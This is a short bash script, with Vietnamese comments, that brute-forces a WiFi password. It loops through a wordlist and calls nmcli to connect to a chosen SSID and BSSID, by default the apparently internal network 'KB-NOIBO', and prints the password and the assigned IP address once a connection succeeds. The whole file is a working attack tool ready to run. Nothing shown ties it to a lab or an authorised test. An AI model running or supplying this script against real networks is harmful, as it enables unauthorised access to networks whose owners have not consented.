#!/usr/bin/env bash
# Thử kết nối bằng wordlist (không cần root)
# Usage: ./connect-wordlist.sh [SSID]
set -euo pipefail

ROOT="$(cd "$(dirname "$0")" && pwd)"
# shellcheck source=lib/target.sh
source "$ROOT/lib/target.sh"

SSID="${1:-KB-NOIBO}"
IFACE="wlan0"

target_set_paths "$SSID"
target_resolve "$SSID" "$IFACE" || { echo "[-] Không resolve được $SSID"; exit 1; }

WL="$WL_TARGET"
[[ -f "$WL" ]] || WL="$WL10K"
[[ -f "$WL" ]] || { echo "Không có wordlist"; exit 1; }

nmcli radio wifi on 2>/dev/null || true
sleep 1

echo "[*] $SSID → $BSSID — thử $(wc -l < "$WL") mật khẩu..."

while IFS= read -r pass || [[ -n "$pass" ]]; do
  [[ -z "$pass" || "$pass" =~ ^[[:space:]]*# ]] && continue
  if nmcli dev wifi connect "$SSID" password "$pass" bssid "$BSSID" 2>/dev/null; then
    echo "[+] KẾT NỐI OK — mật khẩu: $pass"
    nmcli -g GENERAL.STATE,IP4.ADDRESS dev show "$IFACE" 2>/dev/null || true
    exit 0
  fi
done < "$WL"

echo "[-] Wordlist không khớp."
exit 1
